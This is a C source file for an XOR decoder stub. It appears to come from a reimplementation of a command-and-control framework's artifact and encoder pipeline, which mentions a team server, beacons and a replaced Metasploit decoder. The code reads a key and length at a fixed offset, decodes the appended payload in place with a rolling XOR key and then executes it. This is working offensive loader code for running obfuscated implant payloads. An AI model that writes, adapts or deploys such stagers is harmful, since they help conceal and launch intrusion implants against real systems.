/* stagers/xor.c - the decoder a script asks for: &encode(data, "xor", arch)
 * (aggressor/bridges/ArtifactBridge takes them in that order: data, encoder,
 * arch) hands back bytes that, run, decode the
 * data and run it. It used to be a decoder out of resources/xor.bin (1,120
 * variants of one Metasploit decoder, 47 KB) or xor64.bin, with
 * encoders.XorEncoder's words behind it.
 *
 * Built like a stager - stagers/build.py, per architecture, the same COFF
 * rules, the same prologue - but on its own, without core.c: there is
 * nothing to fetch and no API is needed. The team server puts
 *
 *     u32 key, u32 length ^ key, u32 words...
 *
 * - the stagers' wire format (stager.h) - at byte STG_X_WIRE of the blob:
 * build.py pads the blob with zeros to exactly that many bytes (and is red
 * on code that would not fit in front of it), so the words begin there
 * whoever appends them. There is no marker to look for: a plain compare
 * would carry it in the code, as the compare's own immediate, and a scan
 * from the code's first byte would stop on that (two builds of the first
 * version did).
 *
 * The words are decoded where they lie - the memory is the caller's to make
 * writable, as it was for the official decoder - and called at their first
 * byte.
 *
 * What the thread ends with: STG_E_STAGE for a head that does not hold
 * together (no length, not a whole number of words, past 256 MB - also what
 * a blob with nothing behind it reads: zeros), and STG_E_RETURN with what
 * the stage returned when it comes back - which a beacon never does. */

#include "stager.h"

#define STG_X_WIRE        0x100         /* the words begin here: build.py pads the blob to it */
#define STG_X_LIMIT       0x10000000UL  /* 256 MB of words */

unsigned long __cdecl stg_entry(void * code) {
    unsigned long * q = (unsigned long *)((unsigned char *)code + STG_X_WIRE);
    unsigned long key, len, c;
    unsigned char * d;

    key = q[0];
    len = q[1] ^ key;
    if (len == 0 || (len & 3) != 0 || len > STG_X_LIMIT)
        return STG_E_STAGE;
    d = (unsigned char *)(q + 2);
    do {
        c = *(unsigned long *)d;
        c ^= key;
        key ^= c;
        *(unsigned long *)d = c;
        d += 4;
        len -= 4;
    } while (len != 0);
    c = ((STG_STAGE)(q + 2))(0);
    return STG_E_RETURN + (c & 0xFF);
}
